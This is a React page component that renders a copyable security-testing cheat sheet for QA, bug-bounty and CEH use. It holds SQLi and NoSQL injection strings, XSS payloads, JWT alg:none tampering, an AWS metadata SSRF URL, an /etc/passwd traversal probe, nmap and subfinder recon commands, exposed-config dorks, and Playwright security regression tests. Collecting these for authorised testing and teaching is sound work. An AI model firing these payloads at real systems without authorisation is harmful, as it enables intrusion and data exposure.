'use client';

import { useMemo, useState } from 'react';
import { Code2, Search } from 'lucide-react';
import { CopyButton } from '@/components/CopyButton';

type SheetCategory =
  | 'All'
  | 'SQLi'
  | 'XSS'
  | 'Auth & IDOR'
  | 'SSRF & SSTI'
  | 'Recon & Nmap (CEH)'
  | 'Playwright Security QA';

interface CheatItem {
  title: string;
  category: Exclude<SheetCategory, 'All'>;
  code: string;
  note: string;
}

const CHEAT_ITEMS: CheatItem[] = [
  {
    title: 'Classic SQLi Boolean Auth Bypass',
    category: 'SQLi',
    code: `' OR '1'='1'--`,
    note: 'Tests unparameterized string concatenation in login/filter fields.',
  },
  {
    title: 'SQLi Time-Based Blind Probe (Postgres / MySQL)',
    category: 'SQLi',
    code: `'; SELECT pg_sleep(5)--\n' OR SLEEP(5)--`,
    note: 'If the HTTP response takes ~5 seconds longer, blind SQLi is likely present.',
  },
  {
    title: 'NoSQL Injection JSON Operator Probe',
    category: 'SQLi',
    code: `{"email": {"$ne": null}, "password": {"$ne": null}}`,
    note: 'Tests MongoDB/NoSQL login APIs that fail to validate string types.',
  },
  {
    title: 'Reflected / Stored XSS Event Handler (Works in innerHTML)',
    category: 'XSS',
    code: `<img src=x onerror=alert(document.domain)>`,
    note: 'Safe proof-of-concept showing JS execution in the target origin.',
  },
  {
    title: 'Attribute Breakout XSS',
    category: 'XSS',
    code: `"><svg onload=alert(1)>`,
    note: 'Escapes HTML attributes like <input value="...">. ',
  },
  {
    title: 'JavaScript URI Link Probe',
    category: 'XSS',
    code: `javascript:alert(document.domain)`,
    note: 'Test in profile website, redirect, or button href fields.',
  },
  {
    title: 'JWT alg:none Header Tamper',
    category: 'Auth & IDOR',
    code: `{"alg":"none","typ":"JWT"}`,
    note: 'Base64url-encode as header and strip signature to test weak JWT verification.',
  },
  {
    title: 'Mass Assignment JSON Extension',
    category: 'Auth & IDOR',
    code: `{"name": "QA User", "role": "admin", "isAdmin": true, "isVerified": true}`,
    note: 'Append privileged fields to PATCH /api/me or POST /api/register.',
  },
  {
    title: 'Parallel Race Condition Console Snippet',
    category: 'Auth & IDOR',
    code: `Promise.all(Array.from({length: 10}, () => fetch('/api/redeem', {method:'POST', credentials:'include'})))`,
    note: 'Tests single-use coupons, gift cards, or wallet transfers against concurrent requests.',
  },
  {
    title: 'SSTI Math Evaluation Probes',
    category: 'SSRF & SSTI',
    code: `{{7*7}}  \${7*7}  <%= 7*7 %>`,
    note: 'If rendered output prints "49", server-side template injection is confirmed.',
  },
  {
    title: 'AWS / Cloud Metadata SSRF Probe',
    category: 'SSRF & SSTI',
    code: `http://169.254.169.254/latest/meta-data/`,
    note: 'Test in webhooks, PDF generators, and "Import from URL" features.',
  },
  {
    title: 'Path Traversal File Read Probe',
    category: 'SSRF & SSTI',
    code: `../../../../etc/passwd`,
    note: 'Test in ?file=, ?download=, or ?template= query parameters.',
  },
  {
    title: 'CEH Nmap SYN + Service Version + Default Scripts',
    category: 'Recon & Nmap (CEH)',
    code: `nmap -sS -sV -sC -oN scan.txt target.com`,
    note: 'Classic CEH scanning command to enumerate open ports and service banners.',
  },
  {
    title: 'Subdomain Enumeration + Live Host Check',
    category: 'Recon & Nmap (CEH)',
    code: `subfinder -d target.com -silent | httpx -status-code -title`,
    note: 'Passive Bug Bounty recon one-liner to find live staging/dev subdomains.',
  },
  {
    title: 'Google Dork: Exposed Configs & Backups',
    category: 'Recon & Nmap (CEH)',
    code: `site:target.com (ext:env OR ext:sql OR ext:log OR ext:bak)`,
    note: 'Passive OSINT check for accidentally indexed sensitive files.',
  },
  {
    title: 'Playwright: Assert Security Headers & HttpOnly Cookie',
    category: 'Playwright Security QA',
    code: `test('security headers & cookie flags are enforced', async ({ request, context }) => {
  const res = await request.get('https://staging.yourapp.com/');
  expect(res.headers()['x-content-type-options']).toBe('nosniff');
  expect(res.headers()['x-frame-options']).toMatch(/DENY|SAMEORIGIN/i);
  const cookies = await context.cookies();
  const session = cookies.find(c => c.name === 'session');
  if (session) {
    expect(session.httpOnly).toBe(true);
    expect(session.secure).toBe(true);
  }
});`,
    note: 'Drop into your Playwright regression suite to catch header/cookie regressions in CI.',
  },
  {
    title: 'Playwright: Automated IDOR Regression Check',
    category: 'Playwright Security QA',
    code: `test('User B cannot read User A invoice (IDOR)', async ({ request }) => {
  const res = await request.get('https://staging.yourapp.com/api/v1/invoices/1041', {
    headers: { Authorization: \`Bearer \${process.env.USER_B_TOKEN}\` },
  });
  expect([403, 404]).toContain(res.status());
});`,
    note: 'Automated QA check that prevents IDOR regressions on every pull request.',
  },
];

const CATEGORIES: SheetCategory[] = [
  'All',
  'SQLi',
  'XSS',
  'Auth & IDOR',
  'SSRF & SSTI',
  'Recon & Nmap (CEH)',
  'Playwright Security QA',
];

export default function CheatSheetsPage() {
  const [category, setCategory] = useState<SheetCategory>('All');
  const [query, setQuery] = useState('');

  const filtered = useMemo(() => {
    return CHEAT_ITEMS.filter((item) => {
      const catOk = category === 'All' || item.category === category;
      const q = query.trim().toLowerCase();
      const qOk =
        !q ||
        item.title.toLowerCase().includes(q) ||
        item.code.toLowerCase().includes(q) ||
        item.note.toLowerCase().includes(q);
      return catOk && qOk;
    });
  }, [category, query]);

  return (
    <div className="mx-auto max-w-6xl px-4 py-10 sm:px-6 lg:px-8 space-y-8">
      <div className="rounded-2xl border border-slate-800/90 bg-gradient-to-br from-[#0D1528] to-[#080D1A] p-6 sm:p-8 flex flex-wrap items-center justify-between gap-4">
        <div>
          <div className="inline-flex items-center gap-2 rounded-full border border-cyan-500/30 bg-cyan-500/10 px-3 py-1 text-xs font-medium text-cyan-300 mb-3">
            <Code2 className="h-3.5 w-3.5" />
            <span>One-Click Copy QA, CEH &amp; Bug Bounty Vault</span>
          </div>
          <h1 className="text-2xl sm:text-3xl font-extrabold text-white tracking-tight">
            Payloads, Commands &amp; Playwright Security Snippets
          </h1>
          <p className="mt-1.5 text-sm text-slate-300">
            Keep this tab open during sprints, Bug Bounty sessions, or CEH labs for instant, safe testing probes.
          </p>
        </div>

        <div className="relative w-full sm:w-72">
          <Search className="pointer-events-none absolute left-3 top-1/2 h-4 w-4 -translate-y-1/2 text-slate-400" />
          <input
            type="text"
            value={query}
            onChange={(e) => setQuery(e.target.value)}
            placeholder="Search nmap, xss, playwright..."
            className="w-full rounded-xl border border-slate-800 bg-slate-900 py-2.5 pl-9 pr-4 text-sm text-white placeholder:text-slate-500 focus:border-cyan-500/60 focus:outline-none"
          />
        </div>
      </div>

      <div className="flex flex-wrap gap-2">
        {CATEGORIES.map((c) => (
          <button
            key={c}
            type="button"
            onClick={() => setCategory(c)}
            className={`rounded-lg px-3.5 py-1.5 text-xs font-medium cursor-pointer transition-all ${
              category === c
                ? 'bg-emerald-500 text-slate-950 font-semibold'
                : 'border border-slate-800 bg-[#0B1120] text-slate-300 hover:border-slate-700'
            }`}
          >
            {c}
          </button>
        ))}
      </div>

      <div className="grid grid-cols-1 gap-4 md:grid-cols-2">
        {filtered.map((item, idx) => (
          <div
            key={idx}
            className="rounded-2xl border border-slate-800/90 bg-[#0B1120] p-5 flex flex-col justify-between gap-3"
          >
            <div className="flex items-start justify-between gap-2">
              <div>
                <span className="rounded bg-slate-800 px-2 py-0.5 text-[10px] font-mono text-cyan-300">
                  {item.category}
                </span>
                <h3 className="mt-1.5 text-sm font-bold text-white">{item.title}</h3>
              </div>
              <CopyButton text={item.code} label="Copy" />
            </div>

            <pre className="overflow-x-auto rounded-lg border border-slate-800 bg-slate-950 p-3 font-mono text-xs text-emerald-300 leading-relaxed">
              {item.code}
            </pre>

            <p className="text-xs text-slate-400">{item.note}</p>
          </div>
        ))}
      </div>
    </div>
  );
}
